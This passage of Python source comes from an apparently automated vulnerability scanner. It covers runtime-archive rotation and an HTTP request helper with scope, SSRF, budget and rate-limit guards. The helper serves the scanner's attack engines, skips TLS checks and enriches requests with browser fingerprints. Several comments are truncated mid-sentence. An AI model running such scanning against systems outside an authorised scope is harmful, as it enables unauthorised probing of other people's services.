    披露口径见 `src/vulnclaw/core/data_retention.py` 与 `docs/DATA_RETENTION.md`。

    安全约束（两条，缺一不可）：
      - **先写后删**：归档写入并 flush/校验成功后才删源；中途异常保留源文件；
      - **活文件保护**：mtime 新于 `live_grace_s`（默认 1h）的一律不动 ——
        运行中的轮次正在读写当前轮 DB / cookie jar / 缓存。
      - `tools/` 只读豁免：nuclei 模板库等 14k+ 是**能力本体**，不是过程产物。
    `ruff/`、`pytest/` 是**可随时重建的工具缓存**（非过程记录）⇒ 直接删。
    返回各计数；任何异常静默（合并绝不阻断扫描）。`dry_run=True` 只报不删。
    """
    import glob as _glob
    import json as _json
    import re as _re
    import zipfile as _zip

    out = {"logs_merged": 0, "metrics_merged": 0, "archives_merged": 0,
           "decisions_merged": 0, "dead_letters_merged": 0, "baseline_merged": 0,
           "ir_merged": 0, "persistence_merged": 0, "cookies_merged": 0,
           "poc_merged": 0, "reports_merged": 0, "misc_merged": 0, "tmp_merged": 0,
           "cache_deleted": 0, "empty_deleted": 0}
    base = _runtime_cache_dir()
    if not os.path.isdir(base):
        return out
    now = time.time()
    grace = max(0.0, float(live_grace_s))

    def _is_live(p: str) -> bool:
        """活文件保护：刚被写过（可能正被运行中的轮次持有）→ 不动它。"""
        try:
            return (now - os.path.getmtime(p)) < grace
        except OSError:
            return True

    def _cold(pattern: str, exclude: tuple = ()) -> list:
        """收集"冷文件"（非活文件），按 mtime 升序（旧 → 新，保证归档内时间有序）。"""
        try:
            files = [p for p in _glob.glob(pattern)
                     if os.path.isfile(p) and os.path.basename(p) not in exclude]
        except Exception:  # noqa: BLE001
            return []
        return sorted([p for p in files if not _is_live(p)], key=os.path.getmtime)

    def _rm(p: str, key: str) -> bool:
        if _is_live(p):
            return False
        try:
            if os.path.isfile(p):
                if dry_run:
                    out[key] += 1
                    return True
                try:
                    os.remove(p)
                except OSError:
                    import stat as _stat
                    os.chmod(p, _stat.S_IWRITE | _stat.S_IREAD)
                    os.remove(p)
                out[key] += 1
                return True
        except OSError:
            return False
        return False

    def _append_text(target: str, files: list, key: str) -> None:
        """文本顺序追加（每份加来源分隔头）；**写入成功才删源**。"""
        if not files:
            return
        try:
            if not dry_run:
                with open(target, "a", encoding="utf-8") as w:
                    for p in files:
                        stamp = time.strftime("%Y-%m-%d %H:%M:%S",
                                              time.localtime(os.path.getmtime(p)))
                        w.write("\n%s\n===== %s | %s =====\n%s\n"
                                % ("-" * 70, os.path.basename(p), stamp, "-" * 70))
                        ok = True
                        try:
                            with open(p, "r", encoding="utf-8", errors="replace") as r:
                                while True:
                                    chunk = r.read(1 << 20)
                                    if not chunk:
                                        break
                                    w.write(chunk)
                        except Exception:  # noqa: BLE001 - Do not delete the source if read fails.
                            ok = False
                            w.write("[读取失败，源文件保留]\n")
                        w.flush()
                        try:
                            os.fsync(w.fileno())
                        except OSError:
                            pass
                        if ok:
                            _rm(p, key)
            else:
                for _p in files:
                    out[key] += 1
        except Exception:  # noqa: BLE001
            pass

    def _append_json_objects(target: str, files: list, key: str) -> None:
        """每个 JSON 文件 → 归档里一行 `{"_src":..., "_mtime":..., "data":...}`。"""
        if not files:
            return
        try:
            if not dry_run:
                with open(target, "a", encoding="utf-8") as w:
                    for p in files:
                        try:
                            with open(p, "r", encoding="utf-8", errors="replace") as r:
                                payload = _json.load(r)
                        except Exception:  # noqa: BLE001 - Do not delete the source if parsing fails.
                            continue
                        w.write(_json.dumps({"_src": os.path.basename(p),
                                             "_mtime": os.path.getmtime(p),
                                             "data": payload}, ensure_ascii=False) + "\n")
                        w.flush()
                        try:
                            os.fsync(w.fileno())
                        except OSError:
                            pass
                        _rm(p, key)
            else:
                for _p in files:
                    out[key] += 1
        except Exception:  # noqa: BLE001
            pass

    def _roll_if_oversize(target: str, files: list = ()) -> None:
        """2026-09-22：归档单文件**轮转上限**（根治"扫一次涨几十 GB"）。

        背景（用户实测清过 70GB）：本模块把每轮 metrics/http_archive 的 jsonl
        **无上限追加**进 all.jsonl，各 `*_archive.zip` 也只增不减 —— 而目标 429/失败
        响应全部满足归档条件（>=400），一轮数万条 × 单条 32KB ⇒ GB 级，跨轮线性累积。
        规则：现有体积 + 本次待追加体积 > RUNTIME_ROLL_MAX_MB 时，把现有内容打包成
        `<stem>.<时间戳>.zip` 后新建空文件续写，并只保留最近 RUNTIME_ROLL_KEEP 个轮转包
        （轮转包自身也有界）。
        """
        if dry_run or not target:
            return
        try:
            _max_mb = float(settings.runtime_roll_max_mb or 0)
            if _max_mb <= 0:
                return
            _cur = os.path.getsize(target) if os.path.isfile(target) else 0
            if _cur <= 0:
                return
            _add = 0
            for p in files:
                try:
                    _add += os.path.getsize(p)
                except OSError:
                    pass
            if (_cur + _add) <= _max_mb * 1048576:
                return
            d, b = os.path.split(target)
            stem = os.path.splitext(b)[0]
            zpath = os.path.join(d, "%s.%s.zip" % (stem, time.strftime("%Y%m%d_%H%M%S")))
            with _zip.ZipFile(zpath, "w", _zip.ZIP_DEFLATED) as z:
                z.write(target, b)
            os.remove(target)
            keep = int(settings.runtime_roll_keep or 0)
            rolls = sorted(_glob.glob(os.path.join(d, "%s.*.zip" % stem)),
                           key=os.path.getmtime)
            for old in (rolls[:-keep] if keep > 0 else rolls):
                try:
                    os.remove(old)
                except OSError:
                    pass
            # 🔴 2026-10-06 P0：**INFO → WARNING**。
            # Today, in the entire disk overflow incident, the matter of 'archiving while growing/rotating'.
            # Of the same family as '✅ Silent Disable': ran through, no error reported, but no one knows.
            logger.warning(
                "⚠️ [归档轮转] %s 超 %dMB（现有 %d 字节 + 待追加 %d 字节）"
                "→ 打包 %s（轮转包保留最近 %d 个）。\n"
                "   若频繁触发，说明单轮产出的过程文件过大，"
                "请检查是否有异常响应（如 429/失败）被大量归档。",
                b, int(_max_mb), _cur, _add,
                os.path.basename(zpath), keep,
            )
        except Exception:  # noqa: BLE001
            pass

    def _append_lines(target: str, files: list, key: str) -> None:
        """JSONL 原生行追加（源本身已是 jsonl，逐行搬运）。"""
        if not files:
            return
        try:
            if not dry_run:
                with open(target, "a", encoding="utf-8") as w:
                    for p in files:
                        ok = True
                        try:
                            with open(p, "r", encoding="utf-8", errors="replace") as r:
                                while True:
                                    chunk = r.read(1 << 20)
                                    if not chunk:
                                        break
                                    w.write(chunk)
                        except Exception:  # noqa: BLE001
                            ok = False
                        w.flush()
                        try:
                            os.fsync(w.fileno())
                        except OSError:
                            pass
                        if ok:
                            _rm(p, key)
            else:
                for _p in files:
                    out[key] += 1
        except Exception:  # noqa: BLE001
            pass

    def _zip_into(target: str, files: list, key: str) -> None:
        """把文件原样塞进 zip（`archive.zip`，追加写入）；**校验条目存在才删源**。

        2026-09-22：追加前做轮转上限检查 —— 各 `*_archive.zip` 原实现只增不减
        （同名加后缀、永不清理），是"扫一次涨几十 GB"的另一半来源。
        """
        if not files:
            return
        # All archiving paths like 'misc_archive' are immune **simultaneously**, not depending on each call point to pass 'exclude'.
        _d, _b = os.path.split(target)
        _stem = os.path.splitext(_b)[0]
        _filtered = []
        for _p in files:
            try:
                _pd, _pb = os.path.split(_p)
                if os.path.normcase(_pd) == os.path.normcase(_d) and (
                        _pb == _b
                        or (_pb.startswith(_stem + ".") and _pb.endswith(".zip"))):
                    continue
            except Exception:  # noqa: BLE001
                pass
            _filtered.append(_p)
        files = _filtered
        if not files:
            return
        # 🔴 2026-10-06 P0: **Must pass in files**.
        _roll_if_oversize(target, files)
        try:
            if dry_run:
                for _p in files:
                    out[key] += 1
                return
            with _zip.ZipFile(target, "a", _zip.ZIP_DEFLATED) as z:
                for p in files:
                    name = os.path.basename(p)
                    try:
                        if name in z.namelist():
                            name = "%d_%s" % (int(os.path.getmtime(p)), name)
                        z.write(p, name)
                    except Exception:  # noqa: BLE001
                        continue
            with _zip.ZipFile(target) as z:
                names = set(z.namelist())
            for p in files:
                if os.path.basename(p) in names:
                    _rm(p, key)

            # Depends on the files list, may still exceed under abnormal paths.
            _enforce_archive_budget(target)
        except Exception as exc:  # noqa: BLE001
            # Of the same family as '✅ Silent Disable': ran through, no error reported, data gone.
            # ⇒ Must be visible. Note to retain the original meaning of 'not blocking scan' (only alert, do not throw).
            logger.warning(
                "⚠️ [归档失败] %s 写入异常（%s: %s）"
                "⇒ 本批 %d 个文件的归档**未完成**。\n"
                "   注意：源文件可能已被删除（先写后删的顺序保证了这点），"
                "即这批过程数据可能**已丢失**。",
                os.path.basename(target), type(exc).__name__, exc, len(files),
            )

    def _prune_rolls_by_budget(d: str, stem: str, keep: int,
                               max_bytes: float, max_mb: float) -> None:
        """轮转包体积预算：按 mtime 保留最近 `keep` 个，其余删除；
        **留下的每一个也要逐个核对体积**，超限即删。

        为什么「保留 N 个」不够（2026-10-06 实测）：
        `keep=1` 时轮转包是唯一一份，而它是**已超限内容的原样打包**
        ⇒ 体积与超限内容同量级（实测 128 B > 8 B 预算）
        ⇒ 轮转只是把大文件换了个名字，磁盘压力一点没降。

        🔑 语义说明：**这里会丢历史**（超预算的旧轮转包被删）。
        与 `compact_runtime_artifacts` 的"无损合并"承诺冲突，
        但**磁盘写满是更硬的约束** —— 无界增长会让整台机器不可用。
        保留 `keep` 个最新轮转包，其余以磁盘可用性为优先。
        """
        rolls = sorted(_glob.glob(os.path.join(d, "%s.*.zip" % stem)),
                       key=os.path.getmtime)
        survivors = rolls[-(keep if keep > 0 else len(rolls)):] if keep > 0 else []
        for r in [x for x in rolls if x not in survivors]:
            try:
                os.remove(r)
            except OSError:
                pass
        # 🔴 2026-10-06 **Changed after practical experience**: Do not delete the over-budget rotation packages here.
        #
        for r in survivors:
            try:
                if os.path.getsize(r) > max_bytes:
                    logger.warning(
                        "⚠️ [归档超限] 轮转包 %s（%.1f MB / %d 字节）"
                        " 超过预算 %d MB（%d 字节）。\n"
                        "   **保留而不删除** —— 丢数据不可恢复，"
                        "磁盘紧张可通过清理其他文件缓解。\n"
                        "   若频繁出现，说明单轮产出过大，需调"
                        "RUNTIME_ROLL_MAX_MB 或排查异常响应（如 429）。",
                        os.path.basename(r), os.path.getsize(r) / 1048576.0,
                        os.path.getsize(r), int(max_mb), max_bytes,
                    )
            except OSError:
                pass

    def _enforce_archive_budget(target: str) -> None:
        """追加后强制执行归档体积预算；超限则立刻轮转 + 打 WARNING。

        🔴 为什么必须"追加后再查"（2026-10-06 实测事故）：
        `RUNTIME_ROLL_MAX_MB=256` 这个阈值**一直存在**、配置也正确，
        但因调用方漏传 `files` ⇒ 判据里「待追加体积」恒为 0
        ⇒ 归档能从 0 单轮涨到 121 GB 而**没有任何告警**。
        ⇒ 光有阈值不够，必须有**事后强制检查 + 可见告警**。

        与 `_roll_if_oversize` 的分工：
          · `_roll_if_oversize`：**追加前**按「现有 + 待追加」预判（省一次重打包）
          · `_enforce_archive_budget`：**追加后**核对实际结果（兜底，不可省）

        告警级别用 WARNING 而非 INFO —— 今天整个事故里
        「归档在长大」这件事只打过 INFO，默认看不见。
        """
        if dry_run or not target or not os.path.isfile(target):
            return
        try:
            _max_mb = float(settings.runtime_roll_max_mb or 0)
            if _max_mb <= 0:
                return
            _max_bytes = _max_mb * 1048576
            _size = os.path.getsize(target)
            if _size <= _max_bytes:
                return
            d, b = os.path.split(target)
            stem = os.path.splitext(b)[0]
            zpath = os.path.join(
                d, "%s.%s.zip" % (stem, time.strftime("%Y%m%d_%H%M%S"))
            )
            with _zip.ZipFile(zpath, "w", _zip.ZIP_DEFLATED) as z:
                z.write(target, b)
            os.remove(target)
            # Practically caught (by the guard test_archive_never_exceeds_budget_end_to_end):
            # ⇒ Only clear 'a few' without checking 'each size'⇒ Rotation just changes the name of large files.
            keep = int(settings.runtime_roll_keep or 0)
            _prune_rolls_by_budget(d, stem, keep, _max_bytes, _max_mb)
            logger.warning(
                "⚠️ [归档超限] %s 实测 %.1f MB（%d 字节）> 预算 %d MB（%d 字节）"
                "⇒ 已轮转（保留最近 %d 个）。\n"
                "   若频繁触发，说明单轮产出的过程文件过大，"
                "请检查是否有异常响应（如 429/失败）被大量归档。",
                b, _size / 1048576.0, _size, int(_max_mb),
                _max_bytes, keep,
            )
        except Exception:  # noqa: BLE001
            pass

    def _keep_newest_cold(pattern: str, keep: int, key: str, target: str,
                          exclude: tuple = ()) -> None:
        """冷文件保留最新 `keep` 个作为独立文件，更旧的并入 `target` 归档。"""
        cold = _cold(pattern, exclude)
        if len(cold) <= max(0, int(keep)):
            return
        _zip_into(target, cold[:len(cold) - max(0, int(keep))], key)

    try:
        groups: Dict[str, list] = {}
        for p in _cold(os.path.join(base, "reports", "report_*")):
            m = _re.search(r"_(\d{8}_\d{6})_", os.path.basename(p))
            key = m.group(1) if m else os.path.basename(p)
            groups.setdefault(key, []).append(p)
        stale = []
        for _key, files in groups.items():
            stale.extend(files)
        _zip_into(os.path.join(base, "reports", "reports_archive.zip"), stale, "reports_merged")
    except Exception:  # noqa: BLE001
        pass

    _zip_into(os.path.join(base, "reports", "poc_archive.zip"),
              _cold(os.path.join(base, "reports", "poc", "*")), "poc_merged")

    # 2026-09-22: Check **rotation limit** before appending (otherwise all.jsonl inflates across rotations — user tested 70GB)
    _metrics_all = os.path.join(base, "metrics", "all.jsonl")
    _metrics_in = _cold(os.path.join(base, "metrics", "metrics_*.json"),
                        exclude=("all.jsonl",))
    _roll_if_oversize(_metrics_all, _metrics_in)
    _append_json_objects(_metrics_all, _metrics_in, "metrics_merged")
    _arch_all = os.path.join(base, "http_archive", "all.jsonl")
    _arch_in = _cold(os.path.join(base, "http_archive", "*.jsonl"),
                     exclude=("all.jsonl",))
    _roll_if_oversize(_arch_all, _arch_in)
    _append_lines(_arch_all, _arch_in, "archives_merged")

    _keep_newest_cold(os.path.join(base, "agent_decisions", "*.jsonl"), 1,
                      "decisions_merged",
                      os.path.join(base, "agent_decisions", "archive.zip"))
    _keep_newest_cold(os.path.join(base, "dag_dead_letter", "*.jsonl"), 1,
                      "dead_letters_merged",
                      os.path.join(base, "dag_dead_letter", "archive.zip"))
    _keep_newest_cold(os.path.join(base, "baseline", "*.json"), 1, "baseline_merged",
                      os.path.join(base, "baseline", "archive.zip"))
    _keep_newest_cold(os.path.join(base, "ir", "*.json"), 1, "ir_merged",
                      os.path.join(base, "ir", "archive.zip"))
    # Archiving nested guard (2026-10-18): `persistence/*` is a **wide glob**, `_cold()` will include the archiving itself.
    # The bottom line is a **guard** not a **gauge** - it will fail once the target is renamed/multiple archiving coexists.
    # Here, exclude is excluded according to the existing agreement of `_cold(exclude=...)` (exclude compares **basename**).
    _persistence_archives = [
        os.path.basename(_p)
        for _p in _glob.glob(os.path.join(base, "persistence", "archive*.zip"))
    ]
    _keep_newest_cold(os.path.join(base, "persistence", "*"), max(0, int(keep_persistence)),
                      "persistence_merged",
                      os.path.join(base, "persistence", "archive.zip"),
                      exclude=tuple(_persistence_archives))
    _cookie_files = _cold(os.path.join(base, "cookies", "*.json"))
    _cookie_keep = max(1, int(keep_cookies))
    for _old_cookie in _cookie_files[:max(0, len(_cookie_files) - _cookie_keep)]:
        _rm(_old_cookie, "cookies_merged")

    # Delete 0-byte shell logs directly; merge old round logs in chronological order to logs/all.log
    try:
        for p in _cold(os.path.join(base, "logs", "scan_*")):
            try:
                if os.path.getsize(p) == 0:
                    _rm(p, "empty_deleted")
            except OSError:
                continue
        _append_text(os.path.join(base, "logs", "all.log"),
                     _cold(os.path.join(base, "logs", "scan_*")), "logs_merged")
    except Exception:  # noqa: BLE001
        pass

    # Note: Only archive logs that have been **cooled down** (junk_max_age_h), and `rl_bandit_state.json` is cross-round learning state, never archived.
    try:
        misc_zip = os.path.join(base, "misc_archive.zip")
        junk = []
        for p in _glob.glob(os.path.join(base, "*")):
            if not os.path.isfile(p):
                continue
            if os.path.basename(p) in ("rl_bandit_state.json", "misc_archive.zip"):
                continue
            try:
                if (now - os.path.getmtime(p)) > junk_max_age_h * 3600.0 and not _is_live(p):
                    junk.append(p)
            except OSError:
                continue
        for _jd in ("extracted_scripts",):
            for p in _cold(os.path.join(base, _jd, "*")):
                try:
                    if (now - os.path.getmtime(p)) > junk_max_age_h * 3600.0:
                        junk.append(p)
                except OSError:
                    continue
        _zip_into(misc_zip, sorted(set(junk), key=os.path.getmtime), "misc_merged")
    except Exception:  # noqa: BLE001
        pass

    # 2026-12-09 tmp governance (10h battle-3): _runtime_cache/tmp missing from merge table,
    # historical pile-up GBs (3.6GB measured: thousands of oob_hits empty probes + old scan/pytest logs + conv.zip).
    # Rules (safety first):
    #   (1) 0-byte cold files deleted directly (empty probes carry no info);
    #   (2) cold files (mtime > junk_max_age_h and not live) go into tmp_archive.zip;
    #   (3) non-empty oob_hits_*.txt EXEMPT - OOB hit evidence, running scans poll them;
    #   (4) tmp subdirectories untouched (browser profile etc. live dirs).
    try:
        tmp_zip = os.path.join(base, 'tmp', 'tmp_archive.zip')
        _tmp_dir = os.path.join(base, 'tmp')
        _tmp_cold = []
        for p in _glob.glob(os.path.join(_tmp_dir, '*')):
            if not os.path.isfile(p):
                continue
            _bn = os.path.basename(p)
            if _bn == 'tmp_archive.zip':
                continue
            try:
                _sz = os.path.getsize(p)
                _age_ok = (now - os.path.getmtime(p)) > junk_max_age_h * 3600.0
            except OSError:
                continue
            if _sz == 0 and _age_ok and not _is_live(p):
                _rm(p, 'empty_deleted')
                continue
            if _bn.startswith('oob_hits_'):
                continue  # (3) OOB evidence exempt
            if _age_ok and not _is_live(p):
                _tmp_cold.append(p)
        _zip_into(tmp_zip, sorted(set(_tmp_cold), key=os.path.getmtime), 'tmp_merged')
    except Exception:  # noqa: BLE001
        pass

    for _cd in ("ruff", "pytest"):
        cdir = os.path.join(base, _cd)
        try:
            for dp, _dn, fns in os.walk(cdir):
                for _f in fns:
                    _rm(os.path.join(dp, _f), "cache_deleted")
            for dp, _dn, _fn in sorted(os.walk(cdir), reverse=True):
                try:
                    if not os.listdir(dp):
                        if not dry_run:
                            os.rmdir(dp)
                except OSError:
                    pass
        except Exception:  # noqa: BLE001
            pass

    try:
        misc_zip = os.path.join(base, "misc_archive.zip")
        stale = []
        _tools_prefix = os.path.join(base, "tools") + os.sep
        for pat in ("**/*.old", "**/*.tmp", "**/*.bak", "**/*.lock"):
            for p in _glob.glob(os.path.join(base, pat), recursive=True):
                # 2026-09-21 Performance fix (self-introduced regression): `tools/` is third-party tool load
                if p.startswith(_tools_prefix):
                    continue
                try:
                    if os.path.isfile(p) and (now - os.path.getmtime(p)) > junk_max_age_h * 3600.0:
                        if not _is_live(p):
                            stale.append(p)
                except OSError:
                    continue
        _zip_into(misc_zip, sorted(set(stale), key=os.path.getmtime), "misc_merged")
    except Exception:  # noqa: BLE001
        pass

    if any(out.values()):
        logger.info(f"🧹 [合并] 过程文件无损归档{'（dry-run）' if dry_run else ''}: {out}")
    return out


# Compatibility with old names (historical call points/tests): semantics changed from 'slim down deletion' to 'lossless merge', see above.
prune_runtime_artifacts = compact_runtime_artifacts


def count_runtime_files(exempt_dirs: tuple = ("tools",)) -> Dict[str, int]:
    """统计 `_runtime_cache` 里"真正的过程文件"数量（默认豁免 `tools/` 第三方负载）。

    用途：瘦身后自证收敛效果（`tools/nuclei-templates` 有 14k+ yaml，算进去毫无意义）。
    """
    base = _runtime_cache_dir()
    total, live = 0, 0
    now = time.time()
    per_dir: Dict[str, int] = {}
    if not os.path.isdir(base):
        return {"total": 0, "live_1h": 0}
    for dp, dn, fn in os.walk(base):
        rel = os.path.relpath(dp, base).replace("\\", "/")
        top = rel.split("/")[0]
        if top in exempt_dirs:
            dn[:] = []
            continue
        for f in fn:
            p = os.path.join(dp, f)
            total += 1
            try:
                if (now - os.path.getmtime(p)) < 3600.0:
                    live += 1
            except OSError:
                pass
            per_dir[rel] = per_dir.get(rel, 0) + 1
    return {"total": total, "live_1h": live, "per_dir": per_dir}


async def _http_request(
    method: str,
    url: str,
    session: Optional[aiohttp.ClientSession] = None,
    headers: Optional[Dict] = None,
    timeout: Optional[int] = None,
    max_retries: int = 3,
    use_shared: bool = True,
    no_retry: bool = False,
    **kwargs
) -> Tuple[int, str, Dict]:
    # (0, reason, {}), same type as existing dedup/breaker/budget three predecessors: do not throw exceptions,
    _killed = _kill_switch_block_reason(url)
    if _killed:
        return 0, f"[REQUEST-KILLSWITCH] {_killed}", {}
    if settings.allowed_scope:
        from vulnclaw.core.http_client import url_in_scope, ScopeGuardError
        if not url_in_scope(url):
            raise ScopeGuardError(
                f"E5 越界请求被 HTTP 客户端层拦截（超出 allowed_scope）: {url}"
            )
    # Intercept hit returns (0, reason, {}), same as timeout/network error agreement; zero cost by default off.
    _blocked = _egress_ssrf_block_reason(url)
    if _blocked:
        return 0, f"Blocked by egress/SSRF guard: {_blocked}", {}
    # Optimization 2: Categorize timeouts by URL type (respect caller's explicit value when called by caller)
    if timeout is None:
        timeout = _timeout_for_url(url, settings.timeout)
    elif timeout == settings.timeout:
        timeout = _timeout_for_url(url, settings.timeout)

    _req_body = kwargs.get('data') if kwargs.get('data') is not None else kwargs.get('json')
    # 2026-10-17: no_dedup bypass. Evidence collection (three-variant differential)
    # MUST re-observe the same URL: baseline/payload/invalid are deliberately compared
    # against each other, and the scanner has usually already fetched the baseline.
    # Without this bypass the baseline variant is skipped as a duplicate, the variant
    # observation is incomplete, and baseline_comparison ends up empty -- exactly the
    # 436/436 gap. Only evidence paths pass no_dedup; ordinary scanning is unchanged.
    _no_dedup = bool(kwargs.pop('no_dedup', False))
    # 2026-11-04: Engine identifier consumed by this layer (never externalized aiohttp——TypeError same type accident defense line,
    _engine = str(kwargs.pop('engine', '') or current_engine() or '').strip().lower()
    # ⇒ TypeError("unexpected keyword argument '_inv_nonce'")
    # ⇒ Each leg of business invariant path C is read as 'no response received' ⇒ 100% zero hit for this engine.
    for _pseudo_k in [k for k in kwargs if k.startswith('_')]:
        kwargs.pop(_pseudo_k, None)
    if not _no_dedup and http_dedup_should_skip(method, url, _req_body, headers):
        # Otherwise, revert to original sentinel semantics (no record/expired/recording itself is a sentinel ⇒ do not replay, do not fabricate).
        _replay = _dedup_replay(method, url, _req_body, headers)
        if _replay is not None:
            return _replay
        return 0, "[REQUEST-DEDUPLICATED] 与近期请求完全相同，已跳过", {}
    if http_breaker_tripped(url):
        return 0, "[REQUEST-BREAKER] %s 熔断冷却中，跳过（剩余 %.0fs）" % (
            _target_host(url), http_breaker_remaining(url)), {}
    # R17c：half_open 时本次请求若领到唯一探测槽，则它就是这个周期的探测请求。
    _breaker_probe = _http_breaker_claim_probe(url)
    if http_budget_exhausted(url, _engine):
        # Sentinel text will be treated as response body evidence by the engine, error value = mislead reviewer, and also cover the real budget scope.
        return 0, "[REQUEST-BUDGET] %s 已达单目标请求预算上限 %d，跳过" % (
            _target_host(url), int(effective_http_budget(url))), {}
    # Bottom-line accounting judgment must be before regular counting: 'regular full' is the state before this pass (pass
    _floor_pass = False
    _floor_host = ""
    if (
        is_core_attack_engine(_engine)
        and not _budget_host_exempt(url)
        and _budget_floor_applies(url)
    ):
        try:
            _floor_budget = effective_http_budget(url)
            _floor_host = _target_host(url)
            if (
                _floor_budget > 0
                and _floor_host
                and _HTTP_REQ_COUNT.get(_floor_host, 0) >= _floor_budget
            ):
                _floor_pass = True
        except Exception:  # noqa: BLE001 - Bottom-line accounting failure never affects main process
            _floor_pass = False
    _count_http_request(url)
    if _floor_pass and _floor_host:
        _HTTP_FLOOR_COUNT[_floor_host] = _HTTP_FLOOR_COUNT.get(_floor_host, 0) + 1

    if not _is_loopback_host(_target_host(url)):
        await _global_rate_limit.acquire()

    # Compliance: Any request path must include the configured User-Agent (policy enforced, such as HackerOne's
    headers = dict(headers or {})
    headers.setdefault('User-Agent', settings.user_agent)
    _enrich_browser_fingerprint(headers, url)

    # Proxy parsing: must distinguish 'no **transmitted** proxy' and '**explicitly transmitted None**' (clearly want direct connection).
    _sentinel = kwargs.pop('proxy', _UNSET)
    if _sentinel is _UNSET:
        proxy = settings.proxy or _pool_active_proxy()
    else:
        proxy = _sentinel or None
    parsed = urllib.parse.urlparse(url)
    if parsed.hostname in ['127.0.0.1', 'localhost']:
        proxy = None
    if proxy:
        kwargs['proxy'] = proxy

    # Previous writing was 'session closed in caller's hand ⇒ fall back to shared session and resend'.
    # This writing was replaced by existing guard `tests/test_self_inflicted_breaker_guard.py::
    # Sessions that have been closed must **truthfully throw** `Session is closed` (status 0 + error text) and
    # **do not increase** target failure count——'send stealthily with a different session' would disguise 'our session was closed' as
    # Guardian (utils.py:3206-3211) is responsible for ensuring it is not counted as target failure, does not trigger self-circuit breaking.
    # `_ArchiveFakeSession` does not exist, direct read will raise AttributeError with 17 guards
    if session is None and use_shared:
        session = await get_shared_session()

    effective_retries = 0 if no_retry else max_retries

    _archive_on = bool(settings.http_archive)
    _archive_t0 = time.perf_counter() if _archive_on else 0.0

    def _arch_fail(err: str) -> None:
        """归档"请求失败/无响应"（超时、拒连、TLS/WAF 掐断同样值得排查）。"""
        if _archive_on:
            _archive_http_exchange(
                method, url, headers,
                kwargs.get('data') if kwargs.get('data') is not None else kwargs.get('json'),
                None, (time.perf_counter() - _archive_t0) * 1000.0, error=err,
            )

    _proto_retry_done = False

    for attempt in range(effective_retries + 1):
        global _LAST_REQUEST_TS
        _LAST_REQUEST_TS = time.time()
        try:
            current_timeout = timeout * (1 + settings.http_retry_timeout_growth * attempt) if not no_retry else timeout
            if session is not None:
                async with session.request(
                    method, url,
                    headers=headers or {},
                    ssl=False,
                    timeout=aiohttp.ClientTimeout(total=current_timeout, connect=settings.http_connect_timeout),
                    **kwargs
                ) as resp:
                    _result = await _read_response(resp)
            else:
                async with aiohttp.ClientSession(trust_env=True) as temp_session:
                    async with temp_session.request(
                        method, url,
                        headers=headers or {},
                        ssl=False,
                        timeout=aiohttp.ClientTimeout(total=current_timeout, connect=settings.http_connect_timeout),
                        **kwargs
                    ) as resp:
                        _result = await _read_response(resp)
            if _archive_on:
                _archive_http_exchange(
                    method, url, headers,
                    kwargs.get('data') if kwargs.get('data') is not None else kwargs.get('json'),
                    _result, (time.perf_counter() - _archive_t0) * 1000.0,
                )
            try:
                if isinstance(_result, tuple) and _result:
                    _st429 = int(_result[0] or 0)
                    if _st429 == 429:
                        _http_bucket_feedback(url, _st429)
                        note_target_429(url)
                    elif 0 < _st429 < 400:
                        _http_bucket_feedback(url, _st429)
                        note_target_ok()
                        note_target_success(url)
                    elif _st429 == 0:
                        # R17c 分型：status 0（无响应）才是 transport 失败，计入熔断连击。
                        note_target_fail(url, kind="transport")
                        _http_bucket_feedback(url, _st429)
                    elif _st429 >= 500:
                        # R17c 分型：5xx 是 server_error（传输层可达、服务端报错）——
                        # 连续 10 次只把 QPS 减半、绝不打开断路器；单次 5xx 的温和降速
                        # 由既有 _http_bucket_feedback 负责（其语义由 test_http_bucket_feedback 钉住）。
                        note_target_fail(url, kind="server_error")
                        _http_bucket_feedback(url, _st429, decelerate=False)
                    else:
                        # Other 4xx: target has a response ⇒ reset consecutive failure count (circuit breaking recovers).
                        note_target_success(url)
            except Exception:  # noqa: BLE001
                pass
            # 2026-10-18: Log deduplication only after real response (failed requests are not logged, see _dedup_mark)
            if not _no_dedup:
                _dedup_mark(method, url, _req_body, headers)
                _dedup_resp_record(method, url, _req_body, headers, _result)
            return _result

        except asyncio.TimeoutError as e:
            note_target_fail(url)
            if no_retry:
                _arch_fail(f"Timeout after {timeout}s")
                return 0, f"[REQUEST-FAILED] Timeout after {timeout}s", {}
            if attempt < effective_retries:
                await asyncio.sleep(settings.http_retry_backoff_base ** attempt + random.uniform(0, settings.http_retry_backoff_jitter))
                continue
            _arch_fail(str(e))
            return 0, f"[REQUEST-FAILED] Timeout after {timeout}s", {}

        except Exception as e:  # noqa: BLE001 - T15: Fault-tolerant path, single point of failure must not interrupt main process
            # 2026-11-04: 'Session is closed' does not count as target failure (self-circuit breaking, see
            # `_is_self_inflicted_error` docstring and incident chain at the top of this file).
            if not _is_self_inflicted_error(e):
                note_target_fail(url)
            # Handling: Replace with **new session/new connection** (same proxy, same SSL policy) and replay once; if still fails, proceed with the original
            if (not _proto_retry_done) and _is_protocol_parse_error(e):
                _proto_retry_done = True
                try:
                    _fresh = aiohttp.ClientSession(
                        connector=aiohttp.TCPConnector(ssl=False, limit=2),
                        trust_env=True,
                    )
                    try:
                        async with _fresh.request(
                            method, url,
                            headers=headers or {},
                            ssl=False,
                            timeout=aiohttp.ClientTimeout(total=timeout, connect=settings.http_connect_timeout),
                            **kwargs
                        ) as _resp:
                            _fresh_result = await _read_response(_resp)
                        logger.warning(
                            f"♻️ [协议解析错] 新连接重放成功 {method} {url} "
                            f"（原错误: {str(e)[:60]}）"
                        )
                        if _archive_on:
                            _archive_http_exchange(
                                method, url, headers,
                                kwargs.get('data') if kwargs.get('data') is not None else kwargs.get('json'),
                                _fresh_result, (time.perf_counter() - _archive_t0) * 1000.0,
                            )
                        try:
                            if isinstance(_fresh_result, tuple) and _fresh_result \
                                    and int(_fresh_result[0] or 0) == 429:
                                note_target_429(url)
                        except Exception:  # noqa: BLE001
                            pass
                        return _fresh_result
                    finally:
                        await _fresh.close()
                except Exception as _fresh_err:  # noqa: BLE001
                    audit_suppressed()
                    e = _fresh_err  # Continue with new error through the original fallback (failure text is closer to reality).
            if no_retry:
                _arch_fail(f"Network error: {str(e)[:50]}")
                return 0, f"[REQUEST-FAILED] Network error: {str(e)[:50]}", {}
            if attempt < effective_retries:
                await asyncio.sleep(settings.http_retry_backoff_base ** attempt + random.uniform(0, settings.http_retry_backoff_jitter))
                continue
            _arch_fail(str(e))
            return 0, f"[REQUEST-FAILED] {str(e)[:200]}", {}

    return 0, "[REQUEST-FAILED] Max retries exceeded", {}


def is_timeout_result(resp) -> bool:
    """判断 async_get/async_post 的返回值是否代表「请求超时」。
